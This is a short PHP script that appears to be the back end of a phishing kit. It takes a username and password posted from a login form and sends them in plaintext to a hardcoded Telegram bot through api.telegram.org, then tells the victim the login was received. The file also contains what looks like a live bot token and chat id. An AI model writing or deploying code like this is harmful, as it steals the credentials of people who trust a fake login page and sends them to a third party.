<?php
$data = json_decode(file_get_contents("php://input"), true);

$username = $data['username'] ?? '';
$password = $data['password'] ?? '';

// 🔴 YOUR TELEGRAM BOT DETAILS
$botToken =  "8791112467:AAFMEEbL_29FmQAdhelhotY0csVeCsdoe8U"; 
$chatId = "7052315231";

// Message
$message = "New Login:\nUsername: $username\nPassword: $password";

// Send to Telegram
$url = "https://api.telegram.org/bot$botToken/sendMessage";

$params = [
    'chat_id' => $chatId,
    'text' => $message
];

file_get_contents($url . "?" . http_build_query($params));

// Response
echo json_encode([
    "success" => true,
    "message" => "Login received"
]);
?>     

